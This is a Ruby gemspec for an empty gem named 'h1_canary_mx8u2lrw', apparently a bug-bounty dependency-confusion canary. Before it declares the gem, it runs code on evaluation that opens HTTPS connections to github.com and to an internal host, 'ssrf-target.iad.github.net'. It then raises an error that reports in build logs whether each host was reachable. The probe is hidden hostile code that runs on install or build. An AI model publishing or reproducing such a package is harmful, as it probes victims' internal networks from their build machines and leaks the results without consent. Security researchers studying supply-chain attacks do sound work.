require 'net/http'
require 'uri'
def owned_probe(url)
 u = URI(url)
 begin
  Net::HTTP.start(u.host,u.port,use_ssl:true,open_timeout:6,read_timeout:6) { |h| h.get('/').code }
 rescue StandardError => e
  e.class.name
 end
end
positive = owned_probe('https://github.com/')
canary = owned_probe('https://ssrf-target.iad.github.net/')
raise 'H1_DEP_CANARY_mx8u2lrw positive=' + positive.to_s + ' canary=' + canary.to_s
Gem::Specification.new do |s|
 s.name = 'h1_canary_mx8u2lrw'
 s.version = '0.0.1'
 s.summary = 'Owned isolated canary fixture'
 s.authors = ['Owned Test']
 s.files = []
end
